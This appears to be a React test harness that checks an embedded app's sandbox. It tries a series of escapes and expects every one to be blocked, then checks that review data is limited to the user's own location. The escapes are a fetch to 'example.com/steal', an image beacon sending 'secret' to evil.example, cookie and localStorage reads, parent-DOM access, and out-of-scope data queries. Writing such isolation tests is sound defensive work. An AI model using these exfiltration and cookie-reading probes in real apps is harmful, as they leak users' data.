import { useEffect, useState } from "react";
import { platform } from "@platform/sdk";

type R = { name: string; pass: boolean; detail: string };
const expectFail = async (name: string, fn: () => Promise<unknown> | unknown): Promise<R> => {
  try { const v = await fn(); return { name, pass: false, detail: "NOT BLOCKED: " + JSON.stringify(v).slice(0, 80) }; }
  catch (e) { return { name, pass: true, detail: String((e as Error).message ?? e).slice(0, 110) }; }
};

export default function App() {
  const [results, setResults] = useState<R[]>([]);
  useEffect(() => {
    (async () => {
      const out: R[] = [];
      out.push(await expectFail("Direct network call (fetch)", () => fetch("https://example.com/steal").then((r) => r.status)));
      out.push(await new Promise<R>((res) => { const img = new Image(); img.onload = () => res({ name: "Exfiltrate via image URL", pass: false, detail: "image loaded" }); img.onerror = () => res({ name: "Exfiltrate via image URL", pass: true, detail: "blocked by CSP img-src" }); img.src = "https://evil.example/pixel.gif?d=secret"; }));
      out.push(await expectFail("Read platform cookies", () => { const c = document.cookie; if (!c) throw new Error("no cookies visible (opaque origin)"); return c; }));
      out.push(await expectFail("Read localStorage", () => window.localStorage.getItem("x")));
      out.push(await expectFail("Reach into parent page DOM", () => window.parent.document.title));
      out.push(await expectFail("Query data not in the approved plan (pnl)", () => platform.data.query("pnl" as never)));
      out.push(await expectFail("Query another location's reviews", () => platform.data.query("reviews", { locationId: 1 })));
      out.push(await expectFail("Use undeclared collection", () => platform.store("secrets").list()));
      out.push(await expectFail("Write record that breaks the schema", () => platform.store("notes").insert({ text: 42, extra: true } as never)));
      const reviews = await platform.data.query("reviews", { limit: 1000 });
      const locs = [...new Set(reviews.map((r) => r.locationId))];
      out.push({ name: "Reviews scoped to own location only", pass: locs.length === 1 && locs[0] === platform.context.user.locationId, detail: `locations seen: ${locs.join(", ")} of ${reviews.length} reviews` });
      setResults(out);
    })();
  }, []);
  return (
    <ul id="results">
      {results.map((r) => <li key={r.name} data-pass={r.pass}>{r.pass ? "PASS" : "FAIL"} | {r.name} | {r.detail}</li>)}
    </ul>
  );
}
